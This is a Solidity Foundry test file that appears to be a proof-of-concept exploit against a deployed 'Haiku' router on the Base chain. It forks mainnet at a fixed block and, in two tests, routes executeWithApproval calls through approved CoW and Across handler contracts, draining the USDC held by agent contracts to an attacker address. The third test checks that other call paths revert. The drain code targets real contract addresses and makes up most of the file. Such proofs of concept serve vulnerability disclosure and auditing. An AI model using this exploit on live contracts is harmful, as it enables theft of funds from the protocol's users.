// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {Test} from "forge-std/Test.sol";

interface IHaikuRouterX {
    struct Fund { address token; uint256 amount; }
    struct Input { address token; uint256 balanceBps; uint256 amountOrOffset; }
    struct Logic { address to; bytes data; Input[] inputs; uint8 wrapMode; address approveTo; address callback; }
    function executeWithApproval(Fund[] calldata funds, Logic[] calldata logics, address[] calldata tokensReturn) external payable;
    function approvalSigners(address) external view returns (bool);
    function agents(address) external view returns (address);
    function feeRate() external view returns (uint256);
    function currentUser() external view returns (address);
}
interface ICoWERC20RouterX {
    function delegatecallMulticall(address[] calldata targets, bytes[] calldata datas, uint256[] calldata values, address refundTo) external payable returns (bytes[] memory);
}
interface IAcrossHandlerX {
    struct Call { address target; bytes callData; uint256 value; }
    struct Instructions { Call[] calls; address fallbackRecipient; }
    function handleV3AcrossMessage(address token, uint256 amount, address sender, bytes memory message) external;
}
interface IERC20Y {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
}
interface ILM {
    function getNFTPositions() external view returns (uint256[] memory);
    function removeLiquidity(bytes32 uniqueKey) external;
}

contract HaikuFreshApprovalTest is Test {
    IHaikuRouterX constant ROUTER = IHaikuRouterX(0x24aC999FF132B32c5b3956973b6213B0d07eB2C7);
    ICoWERC20RouterX constant COW = ICoWERC20RouterX(0xeeeeee9eC4769A09a76A83C7bC42b185872860eE);
    IAcrossHandlerX constant ACROSS = IAcrossHandlerX(0x924a9f036260DdD5808007E1AA95f08eD08aA569);
    address constant EOA_SIGNER = 0x0Ad6cEA45f98444a922a2b4FE96B8C90F0862D2f;
    address constant USDC = 0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913;
    address constant AGENT_COW = 0x07DE36CdE226beC3A26DBCDBe60CfEBF7d0FA9ac;
    address constant AGENT_ACROSS = 0x1b36092e57A41D867D748b1291bD2DE98Ef7631C;
    uint256 constant BASE_PIN = 74778088;

    function _logicTransfer(address token, address to, uint256 amount) internal pure returns (IHaikuRouterX.Logic memory) {
        IHaikuRouterX.Input[] memory inputs = new IHaikuRouterX.Input[](0);
        return IHaikuRouterX.Logic({
            to: token,
            data: abi.encodeWithSelector(IERC20Y.transfer.selector, to, amount),
            inputs: inputs, wrapMode: 0, approveTo: address(0), callback: address(0)
        });
    }

    function test_fork_fresh_cow_path_drains_42_wei_usdc() public {
        vm.createSelectFork("https://base-rpc.publicnode.com", BASE_PIN);
        assertEq(ROUTER.currentUser(), address(1), "router paused?");
        assertEq(ROUTER.feeRate(), 20, "feeRate");
        assertTrue(ROUTER.approvalSigners(address(COW)), "cow not approvalSigner");
        assertEq(address(ROUTER.agents(address(COW))), AGENT_COW, "agent mismatch");
        uint256 held = IERC20Y(USDC).balanceOf(AGENT_COW);
        emit log_named_uint("AGENT_COW USDC before", held);
        assertEq(held, 42, "held != 42");
        address attacker = makeAddr("attacker");
        IHaikuRouterX.Fund[] memory funds = new IHaikuRouterX.Fund[](0);
        IHaikuRouterX.Logic[] memory logics = new IHaikuRouterX.Logic[](1);
        logics[0] = _logicTransfer(USDC, attacker, held);
        address[] memory tr = new address[](0);
        bytes memory inner = abi.encodeWithSelector(IHaikuRouterX.executeWithApproval.selector, funds, logics, tr);
        address[] memory targets = new address[](1); targets[0] = address(ROUTER);
        bytes[] memory datas = new bytes[](1); datas[0] = inner;
        uint256[] memory vals = new uint256[](1); vals[0] = 0;
        uint256 g0 = gasleft();
        vm.prank(attacker);
        COW.delegatecallMulticall(targets, datas, vals, attacker);
        emit log_named_uint("gas_used", g0 - gasleft());
        assertEq(IERC20Y(USDC).balanceOf(attacker), held);
        assertEq(IERC20Y(USDC).balanceOf(AGENT_COW), 0);
        emit log_named_uint("attacker USDC after", held);
    }

    function test_fork_fresh_across_path_drains_1_wei_usdc() public {
        vm.createSelectFork("https://base-rpc.publicnode.com", BASE_PIN);
        assertTrue(ROUTER.approvalSigners(address(ACROSS)), "across not approvalSigner");
        assertEq(address(ROUTER.agents(address(ACROSS))), AGENT_ACROSS, "agent mismatch");
        uint256 held = IERC20Y(USDC).balanceOf(AGENT_ACROSS);
        emit log_named_uint("AGENT_ACROSS USDC before", held);
        assertEq(held, 1, "held != 1");
        address attacker = makeAddr("attacker");
        IHaikuRouterX.Fund[] memory funds = new IHaikuRouterX.Fund[](0);
        IHaikuRouterX.Logic[] memory logics = new IHaikuRouterX.Logic[](1);
        logics[0] = _logicTransfer(USDC, attacker, held);
        address[] memory tr = new address[](0);
        bytes memory inner = abi.encodeWithSelector(IHaikuRouterX.executeWithApproval.selector, funds, logics, tr);
        IAcrossHandlerX.Call[] memory icalls = new IAcrossHandlerX.Call[](1);
        icalls[0] = IAcrossHandlerX.Call({target: address(ROUTER), callData: inner, value: 0});
        IAcrossHandlerX.Instructions memory ins = IAcrossHandlerX.Instructions({calls: icalls, fallbackRecipient: attacker});
        uint256 g0 = gasleft();
        vm.prank(attacker);
        ACROSS.handleV3AcrossMessage(USDC, 0, attacker, abi.encode(ins));
        emit log_named_uint("gas_used", g0 - gasleft());
        assertEq(IERC20Y(USDC).balanceOf(attacker), held);
        assertEq(IERC20Y(USDC).balanceOf(AGENT_ACROSS), 0);
        emit log_named_uint("attacker USDC after", held);
    }

    function test_fork_fresh_negative_controls() public {
        vm.createSelectFork("https://base-rpc.publicnode.com", BASE_PIN);
        address attacker = makeAddr("attacker");
        assertFalse(ROUTER.approvalSigners(address(0x0Ad6cEA45f98444a922a2b4FE96B8C90F0862D2f)), "eoa unexpectedly approvalSigner");
        assertTrue(ROUTER.approvalSigners(address(0x924a9f036260DdD5808007E1AA95f08eD08aA569)), "across");
        assertTrue(ROUTER.approvalSigners(address(0xeeeeee9eC4769A09a76A83C7bC42b185872860eE)), "cow");
        // 1. Direct call by attacker must revert (InvalidApprovalSigner)
        IHaikuRouterX.Fund[] memory funds = new IHaikuRouterX.Fund[](0);
        IHaikuRouterX.Logic[] memory logics = new IHaikuRouterX.Logic[](1);
        logics[0] = _logicTransfer(USDC, attacker, 1);
        address[] memory tr = new address[](0);
        vm.prank(attacker);
        vm.expectRevert();
        ROUTER.executeWithApproval(funds, logics, tr);
        // 2. EOA listed by dossier as signer is not authorized and has no agent
        assertEq(address(ROUTER.agents(0x0Ad6cEA45f98444a922a2b4FE96B8C90F0862D2f)), address(0));
        vm.prank(0x0Ad6cEA45f98444a922a2b4FE96B8C90F0862D2f);
        vm.expectRevert();
        ROUTER.executeWithApproval(funds, logics, tr);
        // 3. Legacy LM removeLiquidity with unknown key reverts / not callable by attacker
        ILM lm = ILM(0xFB00Db277B422624f911AB199765e2C2953a70C2);
        uint256[] memory ids = lm.getNFTPositions();
        assertEq(ids.length, 1, "base fb00 nft count");
        vm.prank(attacker);
        vm.expectRevert();
        lm.removeLiquidity(bytes32(0));
        // 4. Newer router 0x1905 does not expose working executeWithApproval gate; raw call reverts
        address NEWR = 0x190554F459CB20Ae013854D90840A66285B8Fa80;
        bytes memory inner = abi.encodeWithSelector(IHaikuRouterX.executeWithApproval.selector, funds, logics, tr);
        address[] memory targets = new address[](1); targets[0] = NEWR;
        bytes[] memory datas = new bytes[](1); datas[0] = inner;
        uint256[] memory vals = new uint256[](1); vals[0] = 0;
        vm.prank(attacker);
        vm.expectRevert();
        COW.delegatecallMulticall(targets, datas, vals, attacker);
        emit log_named_uint("negative_controls_checked", 4);
        emit log_named_uint("router_1wei_weth_balance", IERC20Y(0x4200000000000000000000000000000000000006).balanceOf(address(ROUTER)));
    }
}
